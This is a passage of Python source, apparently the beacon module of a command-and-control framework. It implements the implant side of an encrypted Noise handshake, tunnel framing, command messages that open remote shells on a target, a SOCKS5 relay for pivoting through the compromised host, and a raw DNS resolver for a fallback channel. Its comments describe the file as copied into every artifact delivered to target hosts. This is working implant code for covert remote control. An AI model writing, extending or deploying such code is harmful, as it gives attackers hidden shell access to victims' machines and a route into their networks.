    """Noise §5.2 SymmetricState: the chaining key, the handshake hash,
    and the cipher state the two of them key.
    """

    def __init__(self, protocol_name: bytes):
        # InitializeSymmetric pads a protocol name shorter than the hash
        # with zeroes and hashes a longer one. This suite's name is
        # exactly 32 bytes -- SHA-256's output length -- so `h` is the
        # name verbatim and neither case can arise here.
        self._h = protocol_name
        self._ck = protocol_name
        self._cipher = None

    def handshake_hash(self) -> bytes:
        return self._h

    def mix_hash(self, data: bytes) -> None:
        self._h = hashlib.sha256(self._h + data).digest()

    def mix_key(self, input_material: bytes) -> None:
        self._ck, temp_key = _hkdf(self._ck, input_material, 2)
        self._cipher = _CipherState(temp_key)

    def mix_key_and_hash(self, input_material: bytes) -> None:
        self._ck, temp_h, temp_key = _hkdf(self._ck, input_material, 3)
        self.mix_hash(temp_h)
        self._cipher = _CipherState(temp_key)

    # `psk` is the first token of the first message in psk0, so a cipher
    # state always exists before either of these is reached. Noise's
    # "return the plaintext unchanged when there is no key" case cannot
    # arise in this pattern and is deliberately not implemented: a
    # cleartext payload must never be a reachable outcome here.

    def encrypt_and_hash(self, plaintext: bytes) -> bytes:
        ciphertext = self._cipher.encrypt_with_ad(self._h, plaintext)
        self.mix_hash(ciphertext)
        return ciphertext

    def decrypt_and_hash(self, ciphertext: bytes) -> bytes:
        plaintext = self._cipher.decrypt_with_ad(self._h, ciphertext)
        self.mix_hash(ciphertext)
        return plaintext

    def split(self) -> Tuple[_CipherState, _CipherState]:
        first, second = _hkdf(self._ck, b"", 2)
        return _CipherState(first), _CipherState(second)


class NoiseSession:
    """One side of one `Noise_NKpsk0_25519_AESGCM_SHA256` connection.

    Built through `initiator()` or `responder()`, then driven in order:

        initiator                         responder
        ---------                         ---------
        message_one = initiate(payload)
                              -------->   payload = respond(message_one)
        complete(message_two) <--------    message_two = reply()
        encrypt() / decrypt()              encrypt() / decrypt()

    `respond` hands back the first message's payload because that payload
    is how the responder learns what kind of connection this is; it is
    authenticated before it is returned, so a caller may dispatch on it.
    `reply` exists because something has to produce message 2, and the
    responder cannot produce it until it has read message 1.

    `encrypt` returns the bare Noise message. The `>H` length prefix is
    the framing layer's, not this one's.

    A call in the wrong order raises RuntimeError; a peer that fails to
    authenticate, or a message that is malformed or tampered with, raises
    ValueError. The two are kept distinct on purpose: the tunnel server
    catches ValueError to mean "this peer is not ours, say nothing and
    close", and must not swallow its own sequencing bugs with it.
    """

    PROTOCOL_NAME = b"Noise_NKpsk0_25519_AESGCM_SHA256"
    # Noise's own cap, and the one the `>H` length prefix above this can
    # express. The tag is inside it, so the plaintext ceiling is 65519.
    MAX_MESSAGE_LEN = 65535
    MAX_PAYLOAD_LEN = MAX_MESSAGE_LEN - GCM_TAG_LEN

    def __init__(self, is_initiator: bool,
                 static_public: Optional[bytes] = None,
                 static_private: Optional[bytes] = None,
                 psk: Optional[bytes] = None,
                 psk_lookup: Optional[Callable[[], Iterable[bytes]]] = None,
                 prologue: bytes = b""):
        self._is_initiator = bool(is_initiator)
        self._prologue = prologue
        self._psk_lookup = psk_lookup
        self._stage = _NOISE_START
        self._e_private = None
        self._e_public = None
        self._re = None
        self._send = None
        self._recv = None
        # The PSK that authenticates this connection. Known from the start
        # on the initiator, and only after `respond` on the responder,
        # which has to find out which of several it is -- the caller reads
        # it back to map the connection to the build it belongs to.
        self.psk = None
        # Noise's GetHandshakeHash, available once the handshake is done.
        self.handshake_hash = None
        if self._is_initiator:
            self._static_private = None
            self._static_public = _noise_32_bytes(
                static_public, "Noise responder static public key")
            self.psk = _noise_32_bytes(psk, "Noise pre-shared key")
        else:
            self._static_private = _noise_32_bytes(
                static_private, "Noise responder static private key")
            # NK's pre-message is the responder's static public key, which
            # the responder therefore has to derive from its own private
            # one rather than being handed both.
            self._static_public = _x25519(self._static_private,
                                          _X25519_BASEPOINT)
        self._sym = self._initial_symmetric()

    @classmethod
    def initiator(cls, server_public: bytes, psk: bytes,
                  prologue: bytes = b"") -> "NoiseSession":
        """The implant's side: the server's static public key and one PSK,
        both baked into the build.

        `prologue` is empty in this deployment. It is a parameter because
        the published Noise test vectors specify a non-empty one, and
        replaying those vectors is the only check on this implementation
        that does not come from this implementation.
        """
        return cls(True, static_public=server_public, psk=psk,
                   prologue=prologue)

    @classmethod
    def responder(cls, static_private: bytes,
                  psk_lookup: Callable[[], Iterable[bytes]],
                  prologue: bytes = b"") -> "NoiseSession":
        """The server's side: its static private key, and a callable that
        returns the PSKs it is willing to accept.

        A lookup rather than one key because a deployment holds one PSK
        per build and cannot know which build a connection belongs to
        until the connection authenticates. It is called once per
        handshake, and the list it returns is the whole bound on the work
        an unauthenticated peer can cause.
        """
        return cls(False, static_private=static_private,
                   psk_lookup=psk_lookup, prologue=prologue)

    # ── The handshake ──

    def initiate(self, payload: bytes = b"") -> bytes:
        """Message 1, `psk, e, es`, carrying `payload`."""
        self._require(True, _NOISE_START, "initiate")
        self._check_payload_fits(payload, _NOISE_KEY_LEN)
        sym = self._sym
        sym.mix_key_and_hash(self.psk)
        public = self._ephemeral_public()
        sym.mix_hash(public)
        # Noise §9: in a PSK handshake the ephemeral is mixed into the
        # chaining key as well as the hash. That is what makes two first
        # messages with the same PSK and the same payload differ in every
        # byte rather than only in the ephemeral.
        sym.mix_key(public)
        sym.mix_key(_x25519(self._e_private, self._static_public))
        message = public + sym.encrypt_and_hash(payload)
        self._stage = _NOISE_SENT_MESSAGE_ONE
        return message

    def respond(self, message: bytes) -> bytes:
        """Read message 1 and return its payload, authenticated.

        Each PSK the lookup offers is tried until one authenticates the
        message. Every failure is a GCM tag failure and nothing else: the
        work per candidate is two HKDFs and one tag check, and the one
        Diffie-Hellman the message needs does not depend on the PSK, so it
        is done once. A candidate that is not 32 bytes raises rather than
        being skipped -- a malformed key in the store is a configuration
        fault, and silently excluding it would turn it into a build that
        mysteriously cannot connect.
        """
        self._require(False, _NOISE_START, "respond")
        self._check_message_length(message, "message 1")
        remote_ephemeral = bytes(message[:_NOISE_KEY_LEN])
        ciphertext = bytes(message[_NOISE_KEY_LEN:])
        # From here the session is spent whatever happens: a peer gets one
        # attempt, and a failure leaves nothing a caller could retry on.
        self._stage = _NOISE_FAILED
        candidates = [_noise_32_bytes(psk, "Noise pre-shared key")
                      for psk in self._psk_lookup()]
        if not candidates:
            raise ValueError(
                "no pre-shared keys to try: a responder with no registered "
                "build cannot authenticate anybody")
        shared = _x25519(self._static_private, remote_ephemeral)
        for psk in candidates:
            sym = self._initial_symmetric()
            sym.mix_key_and_hash(psk)
            sym.mix_hash(remote_ephemeral)
            sym.mix_key(remote_ephemeral)
            sym.mix_key(shared)
            try:
                payload = sym.decrypt_and_hash(ciphertext)
            except ValueError:
                continue
            self._sym = sym
            self._re = remote_ephemeral
            self.psk = psk
            self._stage = _NOISE_READ_MESSAGE_ONE
            return payload
        raise ValueError(
            "Noise message 1 did not authenticate under any of the %d "
            "pre-shared keys offered" % len(candidates))

    def reply(self, payload: bytes = b"") -> bytes:
        """Message 2, `e, ee`, carrying `payload`. Completes this side."""
        self._require(False, _NOISE_READ_MESSAGE_ONE, "reply")
        self._check_payload_fits(payload, _NOISE_KEY_LEN)
        sym = self._sym
        public = self._ephemeral_public()
        sym.mix_hash(public)
        sym.mix_key(public)
        sym.mix_key(_x25519(self._e_private, self._re))
        message = public + sym.encrypt_and_hash(payload)
        self._split()
        return message

    def complete(self, message: bytes) -> None:
        """Read message 2 and move to transport.

        The pattern allows message 2 a payload, which this API has no use
        for: it is authenticated, mixed into the handshake hash, and
        dropped. Nothing downstream may read an unauthenticated byte, so
        there is no path that returns it un-checked.
        """
        self._require(True, _NOISE_SENT_MESSAGE_ONE, "complete")
        self._check_message_length(message, "message 2")
        remote_ephemeral = bytes(message[:_NOISE_KEY_LEN])
        self._stage = _NOISE_FAILED
        sym = self._sym
        sym.mix_hash(remote_ephemeral)
        sym.mix_key(remote_ephemeral)
        sym.mix_key(_x25519(self._e_private, remote_ephemeral))
        sym.decrypt_and_hash(bytes(message[_NOISE_KEY_LEN:]))
        self._split()

    # ── Transport ──

    def encrypt(self, plaintext: bytes) -> bytes:
        """One transport message, unframed."""
        self._require(None, _NOISE_TRANSPORT, "encrypt")
        self._check_payload_fits(plaintext, 0)
        return self._send.encrypt_with_ad(b"", plaintext)

    def decrypt(self, ciphertext: bytes) -> bytes:
        """The plaintext of one transport message, or a ValueError.

        A frame that is tampered with, truncated, replayed or arrives out
        of order all fail here, because the counter is the only sequence
        number the protocol has.
        """
        self._require(None, _NOISE_TRANSPORT, "decrypt")
        if len(ciphertext) > self.MAX_MESSAGE_LEN:
            raise ValueError(
                "transport message is %d bytes; a Noise message is at most "
                "%d" % (len(ciphertext), self.MAX_MESSAGE_LEN))
        return self._recv.decrypt_with_ad(b"", ciphertext)

    # ── Internals ──

    def _initial_symmetric(self) -> _SymmetricState:
        """A SymmetricState with the prologue and the pre-message mixed in.

        Rebuilt rather than copied for each PSK the responder tries: it is
        two SHA-256 calls, where a copy would have to be deep to be safe.
        """
        sym = _SymmetricState(self.PROTOCOL_NAME)
        sym.mix_hash(self._prologue)
        # NK's pre-message, `<- s`. Both ends mix it before the first
        # message, so an initiator aimed at the wrong server fails on the
        # first tag rather than somewhere later and less legibly.
        sym.mix_hash(self._static_public)
        return sym

    def _ephemeral_public(self) -> bytes:
        if self._e_private is None:
            self._e_private, self._e_public = _x25519_keypair()
        return self._e_public

    def _fix_ephemeral(self, private: bytes) -> None:
        """Pin the ephemeral keypair instead of generating one.

        A test seam, and the only way to replay a published test vector,
        which specifies both ephemerals. Production must never call it: an
        ephemeral reused across two handshakes reuses the transport keys
        with it.
        """
        if self._stage != _NOISE_START:
            raise RuntimeError("the ephemeral key is already in use")
        self._e_private = _noise_32_bytes(private,
                                          "Noise ephemeral private key")
        self._e_public = _x25519(self._e_private, _X25519_BASEPOINT)

    def _split(self) -> None:
        first, second = self._sym.split()
        # Noise §5.3: the initiator sends under the first key and receives
        # under the second; the responder has them the other way round.
        if self._is_initiator:
            self._send, self._recv = first, second
        else:
            self._send, self._recv = second, first
        self.handshake_hash = self._sym.handshake_hash()
        self._stage = _NOISE_TRANSPORT

    def _role(self) -> str:
        return "initiator" if self._is_initiator else "responder"

    def _require(self, is_initiator, stage: str, call: str) -> None:
        """Refuse a call this session is not at. `is_initiator` None means
        either role may make it.
        """
        if is_initiator is not None and bool(is_initiator) != self._is_initiator:
            raise RuntimeError(
                "%s() is the %s's call and this session is the %s"
                % (call, "initiator" if is_initiator else "responder",
                   self._role()))
        if self._stage != stage:
            raise RuntimeError(
                "%s() cannot run now: this %s session is at %r, not %r"
                % (call, self._role(), self._stage, stage))

    def _check_payload_fits(self, payload: bytes, overhead: int) -> None:
        limit = self.MAX_PAYLOAD_LEN - overhead
        if len(payload) > limit:
            raise ValueError(
                "payload is %d bytes; at most %d fits here, because the "
                "message and its %d-byte tag together must not exceed %d"
                % (len(payload), limit, GCM_TAG_LEN, self.MAX_MESSAGE_LEN))

    def _check_message_length(self, message: bytes, what: str) -> None:
        shortest = _NOISE_KEY_LEN + GCM_TAG_LEN
        if len(message) < shortest:
            raise ValueError(
                "Noise %s is %d bytes; the shortest valid one is %d, being "
                "a %d-byte ephemeral key, an empty payload and a %d-byte "
                "tag" % (what, len(message), shortest, _NOISE_KEY_LEN,
                         GCM_TAG_LEN))
        if len(message) > self.MAX_MESSAGE_LEN:
            raise ValueError(
                "Noise %s is %d bytes; a Noise message is at most %d"
                % (what, len(message), self.MAX_MESSAGE_LEN))


# ── Tunnel wire format: framing, command messages and SOCKS5 ──

# The wire, outermost first:
#
#   frame           = ">H" length + one Noise message
#   command message = kind(1) + compact JSON object        (inside Noise)
#   SOCKS request   = ver(1)=5 cmd(1) rsv(1)=0 atyp(1) addr port(">H")
#   SOCKS reply     = ver(1)=5 rep(1) rsv(1)=0 atyp(1) addr port(">H")
#
# Every number here is big-endian and every reserved field is present and
# checked, per RFC 1928. Both choices are deliberate and neither is free,
# so the reasons are written down -- in
# `software/c2/tunnel/protocol.py` and in docs/TUNNEL.md, and not here.
# This file is read verbatim into every delivered artifact, so a comment
# in it is a comment on the host, and the only comments worth putting on
# a host are the ones a maintainer of *this* code needs. An empty frame,
# which is the bytes `00 00` exactly, is refused by both `write_frame`
# and `read_frame` for a reason recorded in the same two places.
#
# This section lives in `beacon.py` because `api_beacon_gen` reads exactly
# this one file to build the artifact the tunnel endpoint runs from. A
# helper in another module would pass every test here and be absent on
# target. `software/c2/tunnel/protocol.py` re-exports these names for the
# server side; it holds no second copy.
#
# The SOCKS greeting and the RFC 1929 username/password sub-negotiation
# are deliberately absent. Only the operator-facing side performs those,
# and that side is never delivered to a target, so neither belongs in this
# file.

# The frame length prefix and the SOCKS port, which are the two numbers a
# reader will check the byte order of. One struct for both, because they
# are one decision.
_BE_UINT16 = struct.Struct(">H")

FRAME_PREFIX_LEN = _BE_UINT16.size

# A frame carries one Noise message, so its ceiling is Noise's own -- and
# that is exactly what a `>H` prefix can express, so a frame that fits the
# prefix always fits the cipher and there is no third limit to keep in step.
MAX_FRAME_LEN = NoiseSession.MAX_MESSAGE_LEN

# The plaintext ceiling, a frame's worth less the GCM tag. Aliased from the
# session rather than written as a number again: two names for 65519 is one
# too many, and the second would be the one that goes stale.
MAX_PAYLOAD_LEN = NoiseSession.MAX_PAYLOAD_LEN


def write_frame(sock: socket.socket, payload: bytes) -> None:
    """Write one length-prefixed frame, or refuse before touching `sock`.

    Both refusals happen before any byte goes out, because a prefix on the
    wire with nothing behind it leaves the peer unable to read the stream
    ever again and there is no way to take it back. That is also why the
    prefix and the body go in one `sendall` rather than two: one call
    cannot leave a prefix written and a body unwritten by returning
    between them.

    It is **not** a claim that a frame is atomic against another thread.
    `sendall` loops over partial sends and releases the GIL in each of
    them, so two threads writing one socket could still interleave. That
    is sound here because every socket in this protocol has exactly one
    writer -- the command channel's `send` holds a lock, and a relay
    stream holds one that also orders the nonce -- and a future caller
    that wants a second writer has to bring its own lock rather than read
    one into this function.
    """
    if not payload:
        raise ValueError(
            "an empty frame is the two bytes 00 00 on the wire; this "
            "protocol never sends one")
    if len(payload) > MAX_FRAME_LEN:
        raise ValueError(
            "frame payload is %d bytes; a `>H` prefix tops out at %d"
            % (len(payload), MAX_FRAME_LEN))
    sock.sendall(_BE_UINT16.pack(len(payload)) + payload)


def read_frame(sock: socket.socket) -> bytes:
    """One whole frame's payload, or a ValueError.

    A peer that closes mid-frame raises, and so does one that stalls past
    the socket's own timeout -- the caller sets that, because how long to
    wait is the caller's policy and not this function's. What never
    happens is a short read returned as though it were a whole frame.
    """
    prefix = _read_exactly(sock, FRAME_PREFIX_LEN, "frame length prefix")
    (length,) = _BE_UINT16.unpack(prefix)
    if length == 0:
        raise ValueError(
            "a frame of length 0 is the two bytes 00 00; this protocol "
            "neither sends nor accepts one")
    return _read_exactly(sock, length, "frame body")


def _read_exactly(sock: socket.socket, count: int, what: str) -> bytes:
    """Exactly `count` bytes, or a ValueError naming how far it got."""
    chunks = []
    have = 0
    while have < count:
        chunk = sock.recv(count - have)
        if not chunk:
            raise ValueError(
                "the peer closed after %d of %d bytes of the %s"
                % (have, count, what))
        chunks.append(chunk)
        have += len(chunk)
    return b"".join(chunks)


# ── Command messages ──

MSG_HELLO = 1
MSG_RELAY = 2
MSG_OPEN_RELAY = 3
MSG_PING = 4
MSG_PONG = 5
MSG_CLOSE = 6
MSG_OPEN_SHELL = 7
MSG_SHELL = 8

MESSAGE_KIND_NAMES = {
    MSG_HELLO: "HELLO",
    MSG_RELAY: "RELAY",
    MSG_OPEN_RELAY: "OPEN_RELAY",
    MSG_PING: "PING",
    MSG_PONG: "PONG",
    MSG_CLOSE: "CLOSE",
    MSG_OPEN_SHELL: "OPEN_SHELL",
    MSG_SHELL: "SHELL",
}

MESSAGE_KINDS = tuple(sorted(MESSAGE_KIND_NAMES))

# What an endpoint of this build can do beyond the relay, as HELLO lists it.
# The server sends a feature's messages only to an endpoint that named it,
# because a build that predates one ends its control loop on meeting a kind
# it does not know.
TUNNEL_FEATURES = ("shell",)

# Announced on top of TUNNEL_FEATURES by the endpoint that has no beacon
# above it: the drop-box. See `TunnelEndpoint._hello`.
TUNNEL_FEATURE_STANDALONE = "standalone"

# The terminal a shell session opens with when the operator names none, and
# the largest either end accepts. Both ends clamp against these -- the
# endpoint before its ioctl, the front before it asks for a session -- so
# they live here with the codec and not in either of them.
SHELL_DEFAULT_COLS = 120
SHELL_DEFAULT_ROWS = 40
SHELL_GEOMETRY_MAX = 1000


def _code_list(table: dict) -> str:
    """`1 (HELLO), 2 (RELAY)` -- what an error says it expected instead.

    Built from the table rather than written out, so a renumbering cannot
    leave an error message describing the protocol as it used to be.
    """
    return ", ".join("%d (%s)" % (code, table[code])
                     for code in sorted(table))


def encode_message(kind: int, body: dict) -> bytes:
    """One command message: a kind byte and a compact JSON object.

    JSON rather than a packed struct because this channel carries a handful
    of messages an hour, so being able to read a capture of our own test
    rig is worth more than the bytes. Keys are sorted, so the same body
    always encodes to the same bytes and two captures diff cleanly.
    """
    if kind not in MESSAGE_KIND_NAMES:
        raise ValueError("message kind %r is not one of %s"
                         % (kind, _code_list(MESSAGE_KIND_NAMES)))
    if not isinstance(body, dict):
        raise ValueError("a message body is a JSON object, not %s"
                         % type(body).__name__)
    try:
        text = json.dumps(body, separators=(",", ":"), sort_keys=True)
    except (TypeError, ValueError):
        text = None
    # Raised outside the except block, and without the body in it: a body
    # holds a session token and a hostname, and neither belongs in a log.
    if text is None:
        raise ValueError("a %s body must be JSON-serialisable with string "
                         "keys" % MESSAGE_KIND_NAMES[kind])
    raw = bytes([kind]) + text.encode("utf-8")
    if len(raw) > MAX_PAYLOAD_LEN:
        raise ValueError(
            "a %s message encodes to %d bytes; at most %d fits in one "
            "Noise message" % (MESSAGE_KIND_NAMES[kind], len(raw),
                               MAX_PAYLOAD_LEN))
    return raw


def decode_message(raw: bytes) -> Tuple[int, dict]:
    """The kind and body of one command message, or a ValueError."""
    data = bytes(raw)
    if not data:
        raise ValueError("a command message is at least a kind byte")
    kind = data[0]
    if kind not in MESSAGE_KIND_NAMES:
        raise ValueError("message kind %d is not one of %s"
                         % (kind, _code_list(MESSAGE_KIND_NAMES)))
    try:
        # json.JSONDecodeError and UnicodeDecodeError are both ValueErrors.
        body = json.loads(data[1:].decode("utf-8"))
    except ValueError:
        body = None
    if not isinstance(body, dict):
        raise ValueError("the body of a %s message is not a JSON object"
                         % MESSAGE_KIND_NAMES[kind])
    return kind, body


# ── SOCKS5 requests and replies, RFC 1928 §4 and §6 ──

SOCKS_VERSION = 5

# RFC 1928 reserves byte 3 of both messages and fixes it at zero, so a
# non-zero one here is a malformed message.
_SOCKS_RESERVED = 0

# ver | cmd-or-rep | rsv | atyp, before the address.
_SOCKS_HEADER_LEN = 4

CMD_CONNECT = 1
CMD_BIND = 2
CMD_UDP_ASSOCIATE = 3

SOCKS_COMMAND_NAMES = {
    CMD_CONNECT: "CONNECT",
    CMD_BIND: "BIND",
    CMD_UDP_ASSOCIATE: "UDP ASSOCIATE",
}

# Only CONNECT is answered. The other two still decode, because a peer that
# asks for one has to be refused with REPLY_COMMAND_NOT_SUPPORTED, and a
# refusal cannot be sent for a request that never parsed -- a parse error
# is indistinguishable, from the far end, from a tunnel that has died.
SUPPORTED_COMMANDS = (CMD_CONNECT,)

ATYP_IPV4 = 1
ATYP_DOMAIN = 3
ATYP_IPV6 = 4

SOCKS_ADDRESS_TYPE_NAMES = {
    ATYP_IPV4: "IPv4",
    ATYP_DOMAIN: "domain name",
    ATYP_IPV6: "IPv6",
}

REPLY_SUCCEEDED = 0
REPLY_GENERAL_FAILURE = 1
REPLY_NOT_ALLOWED = 2
REPLY_NETWORK_UNREACHABLE = 3
REPLY_HOST_UNREACHABLE = 4
REPLY_CONNECTION_REFUSED = 5
REPLY_TTL_EXPIRED = 6
REPLY_COMMAND_NOT_SUPPORTED = 7
REPLY_ADDRESS_TYPE_NOT_SUPPORTED = 8

SOCKS_REPLY_NAMES = {
    REPLY_SUCCEEDED: "succeeded",
    REPLY_GENERAL_FAILURE: "general SOCKS server failure",
    REPLY_NOT_ALLOWED: "connection not allowed by ruleset",
    REPLY_NETWORK_UNREACHABLE: "network unreachable",
    REPLY_HOST_UNREACHABLE: "host unreachable",
    REPLY_CONNECTION_REFUSED: "connection refused",
    REPLY_TTL_EXPIRED: "TTL expired",
    REPLY_COMMAND_NOT_SUPPORTED: "command not supported",
    REPLY_ADDRESS_TYPE_NOT_SUPPORTED: "address type not supported",
}


def socks_command_supported(cmd: int) -> bool:
    """Whether this end answers `cmd` rather than refusing it.

    Separate from `decode_socks_request` on purpose, so that a BIND or UDP
    ASSOCIATE request decodes and the caller can answer it with
    REPLY_COMMAND_NOT_SUPPORTED.
    """
    return cmd in SUPPORTED_COMMANDS


def encode_socks_request(cmd: int, atyp: int, address: str,
                         port: int) -> bytes:
    """One SOCKS5 request, RFC 1928 §4.

    `atyp` is passed rather than inferred from `address`: the operator-side
    proxy relays what its client asked for, and a client that sends ATYP=3
    with something that happens to look like an IP literal must still be
    relayed as a name.
    """
    if cmd not in SOCKS_COMMAND_NAMES:
        raise ValueError("SOCKS command %r is not one of %s"
                         % (cmd, _code_list(SOCKS_COMMAND_NAMES)))
    return _encode_socks_envelope(cmd, atyp, address, port)


def decode_socks_request(raw: bytes) -> Tuple[int, int, str, int]:
    """`(cmd, atyp, address, port)` from one whole SOCKS5 request.

    `raw` must be exactly one request and nothing else: on this protocol a
    request arrives as its own frame, so trailing bytes are a malformed
    message rather than the beginning of the relayed stream. A reader
    pulling requests out of a raw TCP stream has to delimit them itself.
    """
    cmd, atyp, address, port = _decode_socks_envelope(raw, "request")
    if cmd not in SOCKS_COMMAND_NAMES:
        raise ValueError("SOCKS command %d is not one of %s"
                         % (cmd, _code_list(SOCKS_COMMAND_NAMES)))
    return cmd, atyp, address, port


def encode_socks_reply(reply: int, atyp: int = ATYP_IPV4,
                       address: str = "0.0.0.0", port: int = 0) -> bytes:
    """One SOCKS5 reply, RFC 1928 §6, where `REPLY_SUCCEEDED` is 0.

    The bound address defaults to `0.0.0.0:0` because RFC 1928 leaves
    BND.ADDR and BND.PORT meaningless when the reply is not a success, and
    every refusal path would otherwise have to invent one.
    """
    if reply not in SOCKS_REPLY_NAMES:
        raise ValueError("SOCKS reply code %r is not one of %s"
                         % (reply, _code_list(SOCKS_REPLY_NAMES)))
    return _encode_socks_envelope(reply, atyp, address, port)


def decode_socks_reply(raw: bytes) -> Tuple[int, int, str, int]:
    """`(reply, atyp, address, port)` from one whole SOCKS5 reply."""
    reply, atyp, address, port = _decode_socks_envelope(raw, "reply")
    if reply not in SOCKS_REPLY_NAMES:
        raise ValueError("SOCKS reply code %d is not one of %s"
                         % (reply, _code_list(SOCKS_REPLY_NAMES)))
    return reply, atyp, address, port


def _encode_socks_envelope(code: int, atyp: int, address: str,
                           port: int) -> bytes:
    """`ver | code | rsv | atyp | addr | port`, where `code` is the CMD of
    a request or the REP of a reply.

    Shared because those two messages differ in nothing else, and a layout
    written down twice is a layout that gets corrected once.
    """
    if not isinstance(address, str):
        raise ValueError("a SOCKS address is text, not %s"
                         % type(address).__name__)
    if not isinstance(port, int) or not 0 <= port <= 0xFFFF:
        raise ValueError("port %r is not a uint16" % (port,))
    return (bytes([SOCKS_VERSION, code, _SOCKS_RESERVED, atyp])
            + _encode_socks_address(atyp, address)
            + _BE_UINT16.pack(port))


def _decode_socks_envelope(raw: bytes,
                           what: str) -> Tuple[int, int, str, int]:
    data = bytes(raw)
    if len(data) < _SOCKS_HEADER_LEN:
        raise ValueError(
            "a SOCKS %s opens with %d bytes of header; this one is %d "
            "bytes long in total" % (what, _SOCKS_HEADER_LEN, len(data)))
    if data[0] != SOCKS_VERSION:
        raise ValueError(
            "a SOCKS %s opens with version %d; this one says %d"
            % (what, SOCKS_VERSION, data[0]))
    if data[2] != _SOCKS_RESERVED:
        raise ValueError(
            "RFC 1928 reserves byte 3 of a %s and fixes it at 0x%02x; this "
            "one is 0x%02x" % (what, _SOCKS_RESERVED, data[2]))
    atyp = data[3]
    address, used = _decode_socks_address(data[_SOCKS_HEADER_LEN:], atyp,
                                          what)
    expected = _SOCKS_HEADER_LEN + used + _BE_UINT16.size
    if len(data) != expected:
        raise ValueError(
            "a SOCKS %s with this address is %d bytes; this one is %d"
            % (what, expected, len(data)))
    (port,) = _BE_UINT16.unpack(data[expected - _BE_UINT16.size:])
    # Byte 1 is the CMD of a request and the REP of a reply; which one it
    # is, and whether this end knows that value, is the caller's to say.
    return data[1], atyp, address, port


def _encode_socks_address(atyp: int, address: str) -> bytes:
    if atyp == ATYP_IPV4:
        return _pack_socks_ip(socket.AF_INET, address, "an IPv4 address")
    if atyp == ATYP_IPV6:
        return _pack_socks_ip(socket.AF_INET6, address, "an IPv6 address")
    if atyp == ATYP_DOMAIN:
        name = address.encode("utf-8")
        if not name:
            raise ValueError("a SOCKS domain name cannot be empty")
        if len(name) > 0xFF:
            raise ValueError(
                "a SOCKS domain name is %d bytes and its length byte tops "
                "out at %d" % (len(name), 0xFF))
        return bytes([len(name)]) + name
    raise ValueError("SOCKS address type %r is not one of %s"
                     % (atyp, _code_list(SOCKS_ADDRESS_TYPE_NAMES)))


def _pack_socks_ip(family: int, address: str, what: str) -> bytes:
    try:
        packed = socket.inet_pton(family, address)
    except (OSError, ValueError):
        packed = None
    if packed is None:
        raise ValueError("%r is not %s" % (address, what))
    return packed


def _decode_socks_address(tail: bytes, atyp: int,
                          what: str) -> Tuple[str, int]:
    """The address in `tail`, and how many of its bytes it took."""
    if atyp == ATYP_IPV4:
        return _unpack_socks_ip(socket.AF_INET, tail, 4, what), 4
    if atyp == ATYP_IPV6:
        return _unpack_socks_ip(socket.AF_INET6, tail, 16, what), 16
    if atyp == ATYP_DOMAIN:
        if not tail:
            raise ValueError("a SOCKS %s with ATYP=3 carries no length byte"
                             % what)
        length = tail[0]
        if length == 0:
            raise ValueError("a SOCKS %s carries an empty domain name"
                             % what)
        if len(tail) < 1 + length:
            raise ValueError(
                "a SOCKS %s promises a %d-byte domain name and carries %d "
                "bytes of it" % (what, length, len(tail) - 1))
        try:
            name = tail[1:1 + length].decode("utf-8")
        except ValueError:
            name = None
        # Refused rather than mangled with a replacement character: a name
        # we cannot read is a name we must not silently resolve.
        if name is None:
            raise ValueError("the domain name in a SOCKS %s is not UTF-8"
                             % what)
        return name, 1 + length
    raise ValueError("SOCKS address type %d is not one of %s"
                     % (atyp, _code_list(SOCKS_ADDRESS_TYPE_NAMES)))


def _unpack_socks_ip(family: int, tail: bytes, size: int,
                     what: str) -> str:
    if len(tail) < size:
        raise ValueError(
            "a SOCKS %s needs %d address bytes and carries %d"
            % (what, size, len(tail)))
    return socket.inet_ntop(family, tail[:size])


# ── Stdlib DNS resolver (TXT + A records) ──

# The resolver port. Named rather than written into the sendto call so a
# test can point this at a listener on a free port: binding 53 needs root,
# and in production dockerd or systemd owns it and forwards to an
# unprivileged listener, so nothing here ever binds it either.
_DNS_PORT = 53


def _dns_query(name: str, qtype: str, server: str, timeout: float = 10,
               status: Optional[dict] = None, source: str = "") -> list:
    """Minimal DNS query using raw UDP sockets. Returns list of strings (TXT) or IPs (A).

    `source` binds the query to one local address, which is what makes the
    way out's radio rung real: its route lives in a table of its own,
    selected by an `ip rule from <address>`, and that rule matches only
    packets whose source *is* that address. A locally-generated datagram
    has an unspecified source until it is bound, so without this the rule
    never matched and the rung installed a route nothing could use while
    reporting success. Empty is every address, which is what every caller
    but that rung passes.
    """
    qtypes = {"A": 1, "TXT": 16}
    qtype_num = qtypes.get(qtype.upper(), 1)

    txn_id = random.randint(0, 0xFFFF)
    flags = 0x0100  # standard query, recursion desired
    header = struct.pack("!HHHHHH", txn_id, flags, 1, 0, 0, 0)

    qname = b""
    for label in name.encode().split(b"."):
        qname += struct.pack("B", len(label)) + label
    qname += b"\x00"
    question = qname + struct.pack("!HH", qtype_num, 1)  # QCLASS=IN

    packet = header + question

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(timeout)
    try:
        if source:
            sock.bind((source, 0))
        sock.sendto(packet, (server, _DNS_PORT))
        data, _ = sock.recvfrom(4096)
    finally:
        sock.close()

    if len(data) < 12:
        return []

    _, resp_flags, qdcount, ancount = struct.unpack("!HHHH", data[:8])
    rcode = resp_flags & 0x0F
    # The caller may need to tell a resolver that said SERVFAIL from one
    # that answered with nothing: an empty list alone conflates them, and
    # the rescue channel's whole trigger rests on the difference.
    if status is not None:
        status["rcode"] = rcode
    if rcode != 0:
        return []

    offset = 12
    for _ in range(qdcount):
        while offset < len(data):
            length = data[offset]
            if length == 0:
                offset += 1
                break
            if (length & 0xC0) == 0xC0:
                offset += 2
                break
            offset += 1 + length
        offset += 4  # QTYPE + QCLASS

    results = []
    for _ in range(ancount):
        if offset >= len(data):
            break
        if (data[offset] & 0xC0) == 0xC0:
            offset += 2
        else:
            while offset < len(data):
                length = data[offset]
                if length == 0:
                    offset += 1
                    break
                if (length & 0xC0) == 0xC0:
                    # A name may end in a pointer after one or more
                    # labels, which is the shape a server writes for the
                    # second record of a CNAME chain. The two high bits
                    # mark it and the pointer is two bytes. Without this
                    # the 0xC0 byte is read as a label length, the walk
                    # skips 193 bytes, and the record this loop is about
                    # is lost. The question section above already reads
                    # it this way.
                    offset += 2
                    break
                offset += 1 + length

        if offset + 10 > len(data):
            break
        rtype, rclass, ttl, rdlength = struct.unpack("!HHIH", data[offset:offset + 10])
        offset += 10
        rdata = data[offset:offset + rdlength]
        offset += rdlength

        if rtype == 1 and len(rdata) == 4:  # A record
